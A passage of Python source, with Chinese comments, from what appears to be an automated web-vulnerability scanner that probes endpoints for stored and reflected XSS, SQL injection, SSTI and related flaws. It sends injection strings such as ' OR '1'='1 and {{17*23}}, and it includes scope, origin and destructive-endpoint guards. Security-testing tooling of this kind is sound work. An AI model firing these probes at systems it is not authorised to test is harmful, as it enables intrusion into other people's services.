    obs_q, obs_b, obs_enc = _observed_2xx_attempt_params(attempts, endpoint, method)
    wm_params: list[str] = []
    if rundir:
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict):
                wm_params = contracts.sanitize_param_names(wm.get("known_params") or ())
        except Exception:                                         # noqa: BLE001
            wm_params = []
    if obs_enc and isinstance(task, dict) and not rc.get("content_type"):
        task = dict(task, _obs_encoding=obs_enc)
    leaf_names = contracts.body_leaf_param_names(rc.get("body_leaf_pointers") or ())
    ordered_leaf_names = [n for n in leaf_names if n.lower() not in ("query", "variables")] + [
        n for n in leaf_names if n.lower() in ("query", "variables")
    ]
    path_names = [name for name, _idx in contracts.path_param_targets(endpoint, rc) if name]
    q_cands = list(dict.fromkeys(
        focus + obs_q + wm_params + q_names + contracts.sanitize_param_names(rc.get("query_params") or ())
        + path_names + need))
    b_cands = list(dict.fromkeys(
        focus + obs_b + wm_params + ordered_leaf_names
        + contracts.sanitize_param_names(rc.get("body_params") or ()) + need))

    def stop_probe(code, reason):
        att = gate_skip_attempt(mk_att, task, code, reason, source="param_differential")
        ref, line, path = audit_fn(rundir, url=endpoint, ok=False, event="probe_skipped",
                                   source="param_differential", extra={"task_id": task.get("task_id"), "reason": code})
        attach_att(att, ev_ref=ref, log_path=path, audit_line=line)
        _append_attempt(att, attempts_out)
        return None

    if attack in ("xss", "upload", "file_upload") and (
        method == "DELETE" or _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(parts.path))
    ):
        return stop_probe("destructive_probe_rejected", "此任务不允许向删除或状态撤销端点发送探针")

    # 3a. 文件上传受控样本与同源回读
    if attack in ("upload", "file_upload"):
        return _run_upload_probe(task, runtime, attempts_out=attempts_out)

    # 3a-2. XXE 无害自定义内部实体三步差分
    if attack == "xxe" or (
        attack in ("xxe", "deserialization")
        and (rc.get("accepts_xml") is True or "xml" in str(rc.get("content_type") or "").lower())
    ):
        xxe_f = _run_xxe_entity_diff(
            task, runtime, attempts_out=attempts_out, auth_denied_out=auth_denied_out,
            b_cands=b_cands,
        )
        if xxe_f is not None:
            return xxe_f
        if attack == "xxe":
            return None

    # 3b. XSS 浏览器探针 / 存储回读
    if attack == "xss":
        if os.environ.get("FX_BROWSER_PROBE", "1") != "0" and "browser_job" in runtime:
            if tools.SCOPE_HOSTS:
                try:
                    tools.check_scope(endpoint)
                except (tools.OutOfScope, ValueError):
                    return stop_probe("browser_scope_rejected", "浏览器目标超出授权作用域")
            task_auth = runtime.get("task_auth")
            if isinstance(task_auth, dict) and task_auth.get("origin"):
                if contracts.url_origin(endpoint) != contracts.url_origin(task_auth["origin"]):
                    return stop_probe("browser_origin_mismatch", "浏览器任务会话与目标不同源")
            browser_attempts = attempts_out if attempts_out is not None else []
            start = len(browser_attempts)
            bf = _browser_xss_probe(task, runtime, attempts_out=browser_attempts)
            if bf is not None:
                return bf
            if any(att.get("stop_reason") == "browser_write_stopped" for att in browser_attempts[start:]):
                return None
        if method in contracts.WRITE_METHODS:
            fields = _candidate_stored_write_fields(task, b_cands, max_fields=4)
            pre_urls = _prune_action_readback(
                discover_readback_candidates(task, endpoint, runtime=runtime),
                task, endpoint)[:5]
            pre_pages = _read_readback_pages(
                req_fn, audit_fn, rundir, pre_urls, "stored_xss_pre", limit=5)

            def _try_stored_xss_field(fld_name, fam, pl, send=req_fn):
                nonce = "parallax_" + uuid.uuid4().hex[:8]
                probe_val = f"{pl} {nonce}"
                if any((pl in (p or {}).get("body", "") or nonce in (p or {}).get("body", ""))
                       for p in pre_pages.values()):
                    return None, False, [], False, False
                w, used_enc, audit_body = _send_write_with_contract(
                    send, task, method, endpoint, {fld_name: probe_val})
                if w is None:
                    stop_probe("write_response_missing", "写请求未收到响应，停止后续写入")
                    return None, False, [], True, False
                w_st = getattr(w, "status_code", None)
                w_text = getattr(w, "text", None) or ""
                w_ref, _wln, _wlp = audit_fn(
                    rundir, method=method, url=endpoint, request_body=audit_body,
                    status=w_st, body=w_text,
                    source="stored_xss",
                    extra={"phase": "write", "encoding": used_enc, "field": fld_name})
                hinted = (
                    contracts.sanitize_param_names(_l0._params_from_error(w_text))
                    if w_st in (400, 422)
                    else []
                )
                if not _is_write_accepted_response(w, endpoint):
                    if w_st in (301, 302, 303, 307, 308, 401, 403, 406):
                        code = "write_redirect_rejected" if w_st < 400 else "write_denied"
                        stop_probe(code, f"写响应 HTTP {w_st} 被拒绝，停止后续写入")
                        return None, False, hinted, True, False
                    return None, False, hinted, False, False
                best = _pick_write_readback(
                    task, endpoint, runtime, pre_pages, w, nonce,
                    req_fn=req_fn, audit_fn=audit_fn, rundir=rundir,
                    source="stored_xss_post", prune_action=True)
                if best is None:
                    return None, False, hinted, False, True
                mk_added = bool((best.get("diff") or {}).get("marker_added"))
                body = best["after"]
                g_status = best["after_status"]
                g_ct = best["content_type"]
                g_ref = best.get("after_ref") or w_ref
                pre_page = pre_pages.get(best["url"]) or {}
                pre_ref = pre_page.get("ref") or ""
                read_resp = types.SimpleNamespace(
                    status_code=g_status, text=body,
                    headers={"Content-Type": g_ct} if g_ct else {},
                    identity_used=None,
                )
                actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
                req_args_json = json.dumps(
                    {"method": method, "url": endpoint, "data": probe_val},
                    ensure_ascii=False)
                rh_json = json.dumps(
                    {"status": g_status, "content_type": g_ct}, ensure_ascii=False)
                ctx = _build_ctx(
                    task, actor_id=actor_id, req_method=method, req_url=endpoint,
                    req_body=audit_body, resp=read_resp,
                    baseline={"actor": actor_id, "url": best["url"],
                              "status": best.get("before_status"), "body": best["before"]},
                    runtime=runtime,
                    extra={"write_readback": {
                        "before_body": best["before"],
                        "after_body": body,
                        "marker": nonce,
                        "payload": probe_val,
                        "write_status": w_st,
                        "readback_url": best["url"],
                        "content_type": g_ct,
                    }},
                )
                verdict = evidence_assert.assess_evidence(
                    "xss", body, req_args_json, g_status, rh_json, context=ctx,
                )
                verdict = _pin_task_resource(verdict, endpoint)
                passed = bool(verdict.get("passed"))
                reason = str(verdict.get("reason") or "")
                supported = bool(verdict.get("supported"))
                if not (passed and supported):
                    if verdict.get("tier") == evidence_assert.TIER_T2:
                        att = mk_att(task, method, endpoint, audit_body,
                                     w_st, body, False, reason,
                                     source="stored_xss")
                        att.update(_verdict_attempt_fields(verdict))
                        attach_att(att, ev_ref=g_ref,
                                   ev_refs=[r for r in (pre_ref, w_ref, g_ref) if r])
                        fnd = _t2_finding_for(
                            task, verdict, attack="xss", endpoint=endpoint,
                            method=method, reason=reason, evidence_ref=g_ref,
                            evidence_refs=[r for r in (pre_ref, w_ref, g_ref) if r],
                            body=body, request_body=audit_body,
                            source="harness:param_differential:xss")
                        if fnd is not None:
                            _project_assert_fields(att, fnd)
                        _append_attempt(att, attempts_out)
                        return fnd, mk_added, hinted, True, True
                    return None, mk_added, hinted, False, True
                ev_refs = [r for r in (pre_ref, w_ref, g_ref) if r]
                att = mk_att(task, method, endpoint, audit_body, w_st,
                             body, True,
                             f"存储型 XSS 写前不存在且读回未编码（{fam}：{reason}）",
                             source="stored_xss")
                att.update(_verdict_attempt_fields(verdict))
                attach_att(att, ev_ref=g_ref or w_ref, ev_refs=ev_refs)
                fnd = _commit_confirmed_finding(
                    task, [att], attempts_out, attack="xss", endpoint=endpoint, method=method,
                    title=f"存储型 XSS：{endpoint} 写入 {fld_name} 后在 {best['url']} 原样回显（{fam}）",
                    model_evidence=body, request={"method": method, "url": endpoint, "body": audit_body},
                    response_short=body, evidence_ref=g_ref or w_ref, evidence_refs=ev_refs,
                    source="harness:param_differential:xss",
                    reason=f"写前基线无该标记，写入已接受（HTTP {w_st}）且读回 {g_status} 可渲染上下文未编码回显（{reason}）",
                    verdict=verdict,
                    extra_fields={"readback_url": best["url"], "write_readback": dict(ctx.get("write_readback") or {})},
                )
                return fnd, mk_added, hinted, True, True

            if len(fields) <= 1:
                active_fld = fields[0]
                cand_list = list(_XSS_CANDIDATES)
            else:
                active_fld = None
                tested_fam0 = set()
                fam0, pl0 = _XSS_CANDIDATES[0]
                remaining_writes = 4

                def locate_request(*args, **kwargs):
                    nonlocal remaining_writes
                    if remaining_writes == 0:
                        return None
                    remaining_writes -= 1
                    return req_fn(*args, **kwargs)

                for cand_fld in fields:
                    if not remaining_writes:
                        break
                    try:
                        tested_fam0.add(cand_fld)
                        fnd0, mk0, hinted0, done0, _acc0 = _try_stored_xss_field(
                            cand_fld, fam0, pl0, locate_request)
                    except Exception as exc:  # noqa: BLE001
                        return stop_probe("stored_xss_error", f"写入或证据处理异常（{type(exc).__name__}）")
                    if done0 or fnd0 is not None:
                        return fnd0
                    if mk0:
                        active_fld = cand_fld
                        break
                    if hinted0:
                        h_fld = next(
                            (h for h in hinted0 if h != cand_fld
                             and (not rc.get("body_params") or h in fields)),
                            None,
                        )
                        if h_fld:
                            active_fld = h_fld
                            break
                if active_fld is None:
                    code = "field_write_budget_exhausted" if not remaining_writes else "field_unconfirmed"
                    return stop_probe(code, "未取得字段回读证据，停止后续写入")
                cand_list = (
                    list(_XSS_CANDIDATES)
                    if active_fld not in tested_fam0
                    else list(_XSS_CANDIDATES[1:])
                )

            for fam, pl in cand_list:
                try:
                    fnd, _mk, _h, done, _acc = _try_stored_xss_field(active_fld, fam, pl)
                    if done or fnd is not None:
                        return fnd
                except Exception as exc:  # noqa: BLE001
                    return stop_probe("stored_xss_error", f"写入或证据处理异常（{type(exc).__name__}）")
        elif method == "GET" and q_cands and os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0":
            bjob_obj = runtime.get("browser_job")
            pw_absent = (
                os.environ.get("FX_BROWSER_PROBE", "1") == "0"
                or bjob_obj is None
                or str(getattr(bjob_obj, "failure", "") or "").startswith("browser launch failed")
            )
            if pw_absent:
                actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
                try:
                    base_resp = req_fn("GET", endpoint, timeout=8, allow_redirects=False)
                except Exception:                                 # noqa: BLE001
                    base_resp = None
                if base_resp is not None:
                    base_body = getattr(base_resp, "text", None) or ""
                    base_st = getattr(base_resp, "status_code", None)
                    base_ref, _, _ = audit_fn(
                        rundir, method="GET", url=endpoint, status=base_st,
                        body=base_body[:600], source="reflected_xss_fallback",
                    )
                    fam, pl = _XSS_CANDIDATES[0]
                    for qk in q_cands[:3]:
                        nonce = "parallax_" + uuid.uuid4().hex[:8]
                        probe_val = f"{pl} {nonce}"
                        qm = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
                        qm[qk] = probe_val
                        q_url = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(qm, doseq=True), ""))
                        try:
                            pr = req_fn("GET", q_url, timeout=8, allow_redirects=False)
                        except Exception:                         # noqa: BLE001
                            break
                        if pr is None:
                            continue
                        p_body = getattr(pr, "text", None) or ""
                        p_st = getattr(pr, "status_code", None)
                        p_ct = _lower_headers(getattr(pr, "headers", None)).get("content-type", "")
                        p_ref, p_ln, p_lp = audit_fn(
                            rundir, method="GET", url=q_url, status=p_st,
                            body=p_body[:600], source="reflected_xss_fallback",
                        )
                        ctx_x = _build_ctx(
                            task, actor_id=actor_id, req_method="GET", req_url=q_url,
                            resp=pr, baseline={"actor": actor_id, "url": endpoint, "status": base_st, "body": base_body},
                            runtime=runtime,
                        )
                        v_x = _pin_task_resource(
                            evidence_assert.assess_evidence(
                                "xss", p_body, json.dumps({"method": "GET", "url": q_url}),
                                p_st, json.dumps({"status": p_st, "content_type": p_ct}), context=ctx_x,
                            ),
                            endpoint,
                        )
                        if bool(v_x.get("passed")) and bool(v_x.get("supported")):
                            why_x = str(v_x.get("reason") or "")
                            ev_refs_x = [r for r in (base_ref, p_ref) if r]
                            att_x = mk_att(task, "GET", q_url, None, p_st, p_body, True, why_x, source="reflected_xss_fallback")
                            att_x.update(_verdict_attempt_fields(v_x))
                            attach_att(att_x, ev_ref=p_ref, ev_refs=ev_refs_x, log_path=p_lp, audit_line=p_ln)
                            return _commit_confirmed_finding(
                                task, [att_x], attempts_out, attack="xss", endpoint=endpoint, method="GET",
                                title=f"反射型 XSS：{endpoint} 参数 {qk} 未编码回显（{fam}）",
                                model_evidence=p_body, request={"method": "GET", "url": q_url},
                                response_short=p_body, evidence_ref=p_ref, evidence_refs=ev_refs_x,
                                source="harness:param_differential:xss_fallback", reason=why_x, verdict=v_x,
                            )
        return None

    # 3a-modern. 协议配置诊断（GraphQL / OAuth / Reset Host / 类型混淆 / 原型合并 / 反序列化）
    if (
        os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0"
        and attack in ("graphql", "oauth_redirect", "weak_reset_token", "type_confusion", "proto_pollution", "deserialization")
    ):
        mod_res = _run_modern_web_diagnostic(
            task, attack, method, endpoint, parts, q_cands, b_cands, rc, runtime, attempts_out,
        )
        if mod_res is not None or attack in ("graphql", "oauth_redirect", "type_confusion", "proto_pollution", "deserialization"):
            return mod_res

    # 3b. 命令注入主动差分
    best_t3_finding = None
    confirmed_param = None
    confirmed_sep = None

    def _should_continue_ctf_extract(fnd_obj) -> bool:
        if not isinstance(fnd_obj, dict) or not isinstance(runtime, dict):
            return False
        if fnd_obj.get("tier") == evidence_assert.TIER_T2:
            return False
        if fnd_obj.get("ctf_flag_matched") is True or fnd_obj.get("ctf_flag_value"):
            return False
        import deep_verify as _dv
        if not _dv.deep_verify_enabled() or _dv.resolve_verify_mode(runtime.get("profile")) != "ctf_extract":
            return False
        if not _dv.ctf_continue_on_safe_t3():
            return False
        return attack in _dv.SUPPORTED_ATTACKS

    skip_safe_by_caller = bool(
        isinstance(task, dict)
        and task.get("_skip_safe_proof") is True
        and isinstance(runtime, dict)
        and str(runtime.get("profile") or "").strip().lower() == "ctf"
    )

    if attack == "cmdi" and not skip_safe_by_caller:
        cmdi_res = _run_cmdi_differential(
            task, runtime, q_cands, b_cands, attempts_out=attempts_out)
        if cmdi_res is not None:
            if not _should_continue_ctf_extract(cmdi_res):
                return cmdi_res
            best_t3_finding = cmdi_res
            cd_meta = cmdi_res.get("cmdi_differential") if isinstance(cmdi_res.get("cmdi_differential"), dict) else {}
            confirmed_param = cd_meta.get("param")
            confirmed_sep = cd_meta.get("sep")

    # 3c. SQLi GET 三发布尔差分
    if best_t3_finding is None and not skip_safe_by_caller and attack == "sqli" and method == "GET" and q_cands:
        param = q_cands[0]

        def _send_q(val, phase):
            path_u = (
                _mutated_path_url(endpoint, rc, param, val)
                if _param_is_path_target(endpoint, rc, param, method) else None
            )
            if path_u:
                u = path_u
            else:
                q = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
                q[param] = val
                u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(q, doseq=True), ""))
            try:
                r = req_fn("GET", u, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                return None
            ref, ln, lp = audit_fn(rundir, method="GET", url=u, status=r.status_code, body=r.text or "",
                                   identity=getattr(r, "identity_used", None), source="sqli_differential",
                                   extra={"phase": phase, "param": param})
            return {"status": r.status_code, "body": r.text or "", "url": u, "param": param, "value": val, "ref": ref, "line": ln, "log_path": lp}

        base = _send_q(_SQLI_NEUTRAL, "baseline")
        if base and base["status"] == 200:
            for t_val, f_val in (("' OR '1'='1", "' AND '1'='2"), ("' OR 1=1-- -", "' AND 1=2-- -")):
                inj = _send_q(t_val, "injected")
                ctrl = _send_q(f_val, "control")
                if not (inj and ctrl and inj["status"] == 200 and ctrl["status"] == 200):
                    continue
                ctx = _build_ctx(
                    task,
                    actor_id=(runtime.get("task_auth") or {}).get("identity_id") or "anonymous",
                    req_method="GET", req_url=inj["url"],
                    differential={"baseline": base, "injected": inj, "control": ctrl},
                    runtime=runtime,
                )
                verdict = evidence_assert.assess_evidence(
                    "sqli", inj["body"], None, inj["status"], "", context=ctx,
                    proposition={
                        "principal": (runtime.get("task_auth") or {}).get("identity_id") or "anonymous",
                        "action": "GET",
                        "resource": endpoint,
                    },
                )
                verdict = _pin_task_resource(verdict, endpoint)
                passed = bool(verdict.get("passed"))
                reason = str(verdict.get("reason") or "")
                supported = bool(verdict.get("supported"))
                if passed and supported and (str(reason).startswith("布尔差分成立") or verdict.get("ctf_flag_matched")):
                    ev_refs = [r for r in (base["ref"], inj["ref"], ctrl["ref"]) if r]
                    pending = []
                    for e in (base, inj, ctrl):
                        a = mk_att(task, "GET", e["url"], None, e["status"], e["body"], e is inj, reason, source="sqli_differential")
                        if e is inj:
                            a.update(_verdict_attempt_fields(verdict))
                        attach_att(a, ev_ref=e["ref"] or "", ev_refs=ev_refs if e is inj else ([e["ref"]] if e["ref"] else None), log_path=e["log_path"] or "", audit_line=e["line"])
                        pending.append(a)
                    sqli_get_res = _commit_confirmed_finding(
                        task, pending, attempts_out, attack="sqli", endpoint=endpoint, method="GET",
                        title=f"{endpoint} 的 {param} 参数存在布尔盲注（{reason[:60]}）",
                        model_evidence=json.dumps({"baseline": base["body"][:250], "injected": inj["body"][:250], "control": ctrl["body"][:250]}, ensure_ascii=False),
                        request={"method": "GET", "url": inj["url"], "body": None},
                        response_short=inj["body"], evidence_ref=inj["ref"] or "", evidence_refs=ev_refs,
                        source="harness:param_differential:sqli", reason=reason, verdict=verdict,
                        extra_fields={"sqli_differential": {"param": param, "baseline_url": base["url"], "injected_url": inj["url"], "control_url": ctrl["url"]}},
                    )
                    if sqli_get_res is not None:
                        if not _should_continue_ctf_extract(sqli_get_res):
                            return sqli_get_res
                        best_t3_finding = sqli_get_res
                        confirmed_param = param
                        break
                if verdict.get("tier") == evidence_assert.TIER_T2:
                    ev_refs = [r for r in (base["ref"], inj["ref"], ctrl["ref"]) if r]
                    att = mk_att(task, "GET", inj["url"], None, inj["status"],
                                 inj["body"], False, reason, source="sqli_differential")
                    att.update(_verdict_attempt_fields(verdict))
                    attach_att(att, ev_ref=inj["ref"] or "", ev_refs=ev_refs,
                               log_path=inj["log_path"] or "", audit_line=inj["line"])
                    _append_attempt(att, attempts_out)
                    return _t2_finding_for(
                        task, verdict, attack="sqli", endpoint=endpoint, method="GET",
                        reason=reason, evidence_ref=inj["ref"] or "",
                        evidence_refs=ev_refs, body=inj["body"],
                        source="harness:param_differential:sqli")

    # 3c-post. SQLi 写表单/登录接口三发布尔差分
    if (
        best_t3_finding is None
        and not skip_safe_by_caller
        and attack == "sqli"
        and method in contracts.WRITE_METHODS
        and method != "DELETE"
        and b_cands
        and not _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(parts.path))
    ):
        param = next(
            (p for p in b_cands if "pass" not in p.lower() and "pwd" not in p.lower() and "secret" not in p.lower()),
            b_cands[0],
        )
        sib_fields = [p for p in b_cands if p != param][:4]
        fixed_sib_val = f"parallax_inv_{uuid.uuid4().hex[:8]}"
        _rc_fd = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
        _rc_pt = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
        sib_defaults = {}
        for sf in sib_fields:
            sfl = sf.lower()
            if any(w in sfl for w in ("pass", "pwd", "secret")):
                sib_defaults[sf] = fixed_sib_val
            else:
                sib_defaults[sf] = contracts.typed_default_value(
                    sf, param_types=_rc_pt, form_defaults=_rc_fd,
                    as_json=True, fallback=fixed_sib_val,
                )

        def _send_b(val, phase):
            structured_d, _ptr_d = _structured_write_payload(rc, param, val)
            ct_d = str(rc.get("content_type") or "").lower()
            is_mp_d = ("multipart" in ct_d) or (
                not ct_d and (rc.get("has_file_input") is True or rc.get("file_fields"))
            )
            if structured_d is not None:
                payload_d = structured_d
            elif is_mp_d:
                payload_d = _write_payload_with_siblings(task, param, val)
            else:
                payload_d = {param: val, **sib_defaults}
            try:
                r, used_enc, raw_b = _send_write_with_contract(req_fn, task, method, endpoint, payload_d)
            except Exception:                                     # noqa: BLE001
                return None
            if r is None:
                return None
            hdrs_low = _lower_headers(getattr(r, "headers", None))
            ref, ln, lp = audit_fn(
                rundir, method=method, url=endpoint, request_body=raw_b,
                status=r.status_code, body=(r.text or "")[:1200],
                identity=getattr(r, "identity_used", None), source="sqli_post_differential",
                extra={"phase": phase, "param": param, "encoding": used_enc},
            )
            return {
                "status": r.status_code,
                "body": r.text or "",
                "url": endpoint,
                "param": param,
                "value": val,
                "raw_body": raw_b,
                "content_type": hdrs_low.get("content-type", ""),
                "headers": hdrs_low,
                "issued_session_cookie": bool(_extract_set_cookies(r)),
                "ref": ref,
                "line": ln,
                "log_path": lp,
            }

        p_base = _send_b(_SQLI_NEUTRAL, "baseline")
        saw_non2xx_flip = False
        _skip_quad_st = (None, 405, 406, 429, 501, 502, 503, 504)
        if p_base and isinstance(p_base.get("status"), int) and p_base["status"] not in (404, 405):
            for t_sfx, f_sfx in (("' OR '1'='1", "' AND '1'='2"), ("' OR 1=1-- -", "' AND 1=2-- -")):
                p_inj = _send_b(_SQLI_NEUTRAL + t_sfx, "injected")
                p_ctl = _send_b(_SQLI_NEUTRAL + f_sfx, "control")
                if not (p_inj and p_ctl):
                    continue
                ctx = _build_ctx(
                    task,
                    actor_id=(runtime.get("task_auth") or {}).get("identity_id") or "anonymous",
                    req_method=method,
                    req_url=endpoint,
                    req_body=p_inj["raw_body"],
                    differential={
                        "param": param,
                        "same_sibling_fields": True,
                        "boolean_pair_verified": True,
                        "baseline": p_base,
                        "injected": p_inj,
                        "control": p_ctl,
                    },
                    runtime=runtime,
                )
                verdict = _pin_task_resource(
                    evidence_assert.assess_evidence(
                        "sqli", p_inj["body"], json.dumps({"url": endpoint, "body": p_inj["raw_body"]}),
                        p_inj["status"], "", context=ctx,
                    ),
                    endpoint,
                )
                passed = bool(verdict.get("passed"))
                reason = str(verdict.get("reason") or "")
                supported = bool(verdict.get("supported"))
                if passed and supported:
                    ev_refs = [r for r in (p_base["ref"], p_inj["ref"], p_ctl["ref"]) if r]
                    pending = []
                    for e in (p_base, p_inj, p_ctl):
                        a = mk_att(task, method, endpoint, e["raw_body"], e["status"], e["body"], e is p_inj, reason, source="sqli_post_differential")
                        if e is p_inj:
                            a.update(_verdict_attempt_fields(verdict))
                        attach_att(a, ev_ref=e["ref"] or "", ev_refs=ev_refs if e is p_inj else ([e["ref"]] if e["ref"] else None), log_path=e["log_path"] or "", audit_line=e["line"])
                        pending.append(a)
                    sqli_post_res = _commit_confirmed_finding(
                        task, pending, attempts_out, attack="sqli", endpoint=endpoint, method=method,
                        title=f"{endpoint} 的 {param} 字段存在 SQL 注入布尔差分（{reason[:60]}）",
                        model_evidence=json.dumps({"baseline": p_base["body"][:220], "injected": p_inj["body"][:220], "control": p_ctl["body"][:220]}, ensure_ascii=False),
                        request={"method": method, "url": endpoint, "body": p_inj["raw_body"]},
                        response_short=p_inj["body"], evidence_ref=p_inj["ref"] or "", evidence_refs=ev_refs,
                        source="harness:param_differential:sqli_post", reason=reason, verdict=verdict,
                        extra_fields={"sqli_differential": {"param": param, "baseline_status": p_base["status"], "injected_status": p_inj["status"], "control_status": p_ctl["status"]}},
                    )
                    if sqli_post_res is not None:
                        if not _should_continue_ctf_extract(sqli_post_res):
                            return sqli_post_res
                        best_t3_finding = sqli_post_res
                        confirmed_param = param
                        break
                if (
                    p_base.get("status") not in _skip_quad_st
                    and p_inj.get("status") not in _skip_quad_st
                    and p_ctl.get("status") not in _skip_quad_st
                    and not (isinstance(p_inj.get("status"), int) and 200 <= p_inj["status"] < 300)
                    and not any(evidence_assert._SSRF_WAF_BLOCK_RE.search(str(e.get("body") or "")) for e in (p_base, p_inj, p_ctl))
                ):
                    _sb = (p_base["status"], evidence_assert._norm_bool_template(p_base["body"], p_base.get("value", "")))
                    _si = (p_inj["status"], evidence_assert._norm_bool_template(p_inj["body"], p_inj.get("value", "")))
                    _sc = (p_ctl["status"], evidence_assert._norm_bool_template(p_ctl["body"], p_ctl.get("value", "")))
                    if _si != _sc and _sc == _sb:
                        saw_non2xx_flip = True

            if (
                best_t3_finding is None
                and saw_non2xx_flip
                and os.environ.get("FX_SQLI_NON2XX_QUAD_DIFF", "1").strip() != "0"
            ):
                u_q = f"pxq_{uuid.uuid4().hex[:6]}"
                q_base = _send_b(u_q, "quad_baseline")
                q_t1 = _send_b(u_q + "' OR '1'='1", "quad_t1")
                q_f1 = _send_b(u_q + "' OR '1'='2", "quad_f1")
                q_t2 = _send_b(u_q + "' OR 'a'='a", "quad_t2")
                q_f2 = _send_b(u_q + "' OR 'a'='b", "quad_f2")
                if all((q_base, q_t1, q_f1, q_t2, q_f2)):
                    q_ctx = _build_ctx(
                        task,
                        actor_id=(runtime.get("task_auth") or {}).get("identity_id") or "anonymous",
                        req_method=method,
                        req_url=endpoint,
                        req_body=q_t1["raw_body"],
                        differential={
                            "param": param,
                            "same_sibling_fields": True,
                            "same_keyword_or_quad": True,
                            "baseline": q_base,
                            "quad_t1": q_t1,
                            "quad_f1": q_f1,
                            "quad_t2": q_t2,
                            "quad_f2": q_f2,
                        },
                        runtime=runtime,
                    )
                    q_verdict = _pin_task_resource(
                        evidence_assert.assess_evidence(
                            "sqli", q_t1["body"], json.dumps({"url": endpoint, "body": q_t1["raw_body"]}),
                            q_t1["status"], "", context=q_ctx,
                        ),
                        endpoint,
                    )
                    q_passed = bool(q_verdict.get("passed"))
                    q_reason = str(q_verdict.get("reason") or "")
                    q_supported = bool(q_verdict.get("supported"))
                    if q_passed and q_supported:
                        q_entries = (q_base, q_t1, q_f1, q_t2, q_f2)
                        ev_refs = [r for r in (e["ref"] for e in q_entries) if r]
                        pending_q = []
                        for e in q_entries:
                            a = mk_att(task, method, endpoint, e["raw_body"], e["status"], e["body"], e is q_t1, q_reason, source="sqli_post_non2xx_quad")
                            if e is q_t1:
                                a.update(_verdict_attempt_fields(q_verdict))
                            attach_att(a, ev_ref=e["ref"] or "", ev_refs=ev_refs if e is q_t1 else ([e["ref"]] if e["ref"] else None), log_path=e["log_path"] or "", audit_line=e["line"])
                            pending_q.append(a)
                        sqli_quad_res = _commit_confirmed_finding(
                            task, pending_q, attempts_out, attack="sqli", endpoint=endpoint, method=method,
                            title=f"{endpoint} 的 {param} 字段存在 SQL 注入布尔差分（{q_reason[:60]}）",
                            model_evidence=json.dumps({
                                "baseline": q_base["body"][:180],
                                "quad_t1": q_t1["body"][:180],
                                "quad_f1": q_f1["body"][:180],
                                "quad_t2": q_t2["body"][:180],
                                "quad_f2": q_f2["body"][:180],
                            }, ensure_ascii=False),
                            request={"method": method, "url": endpoint, "body": q_t1["raw_body"]},
                            response_short=q_t1["body"], evidence_ref=q_t1["ref"] or "", evidence_refs=ev_refs,
                            source="harness:param_differential:sqli_post_quad", reason=q_reason, verdict=q_verdict,
                            extra_fields={"sqli_differential": {
                                "param": param, "mode": "same_keyword_or_quad",
                                "baseline_status": q_base["status"],
                                "quad_t1_status": q_t1["status"], "quad_f1_status": q_f1["status"],
                                "quad_t2_status": q_t2["status"], "quad_f2_status": q_f2["status"],
                            }},
                        )
                        if sqli_quad_res is not None:
                            if not _should_continue_ctf_extract(sqli_quad_res):
                                return sqli_quad_res
                            best_t3_finding = sqli_quad_res
                            confirmed_param = param

    # 3c. SSTI 算术差分
    if best_t3_finding is None and not skip_safe_by_caller and attack == "ssti" and method == "POST":
        cand_fields = list(dict.fromkeys(b_cands + ["tpl", "template", "text", "content", "body", "message", "name"]))
        ct_ssti = str(rc.get("content_type") or "").lower()
        ssti_multipart = bool(
            "multipart" in ct_ssti
            or (not ct_ssti and (rc.get("has_file_input") is True or rc.get("file_fields")))
        )

        def _ssti_send(fld_name, fld_val):
            structured_s, _ptr_s = _structured_write_payload(rc, fld_name, fld_val)
            if structured_s is not None:
                payload_s = structured_s
                kw_s, audit_s, enc_s = _first_write_send_kwargs(task, payload_s, prefer_json=True)
            elif ssti_multipart:
                payload_s = _write_payload_with_siblings(task, fld_name, fld_val)
                kw_s, audit_s, enc_s = _first_write_send_kwargs(task, payload_s, prefer_json=False)
            else:
                payload_s = {fld_name: fld_val}
                kw_s = {"json": payload_s}
                audit_s = json.dumps(payload_s, ensure_ascii=False)
                enc_s = "json"
            resp_s = req_fn("POST", endpoint, timeout=10, allow_redirects=False, **kw_s)
            return resp_s, payload_s, audit_s, enc_s

        for fld in cand_fields[:8]:
            try:
                r0, p0, a0, _e0 = _ssti_send(fld, "parallax (17*23)")
                if getattr(r0, "status_code", None) in (401, 403):
                    if isinstance(auth_denied_out, list):
                        auth_denied_out.append(r0.status_code)
                    break
                r1, p1, a1, _e1 = _ssti_send(fld, "parallax {{17*23}}")
                r2, req_payload, a2, _e2 = _ssti_send(fld, "parallax {{19*29}}")
            except Exception:                                     # noqa: BLE001
                continue
            b0, b1, b2 = (r0.text or ""), (r1.text or ""), (r2.text or "")
            if (200 <= r0.status_code < 300
                    and 200 <= r1.status_code < 300 and 200 <= r2.status_code < 300
                    and not re.search(r"\b391\b", b0)
                    and re.search(r"\b391\b", b1) and "{{" not in b1
                    and re.search(r"\b551\b", b2) and "{{" not in b2):
                req_args_json = json.dumps({"method": "POST", "url": endpoint, "json": req_payload}, ensure_ascii=False)
                actor_id = getattr(r2, "identity_used", None) or (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
                ctx = _build_ctx(
                    task, actor_id=actor_id, req_method="POST", req_url=endpoint,
                    req_body=a2, resp=r2,
                    differential={
                        "baseline": {"status": r0.status_code, "body": b0},
                        "injected": {"status": r1.status_code, "body": b1},
                        "control": {"status": r2.status_code, "body": b2},
                    },
                    runtime=runtime,
                )
                verdict = evidence_assert.assess_evidence(
                    "ssti", b2, req_args_json, r2.status_code, "", context=ctx,
                )
                verdict = _pin_task_resource(verdict, endpoint)
                passed = bool(verdict.get("passed"))
                reason = str(verdict.get("reason") or "")
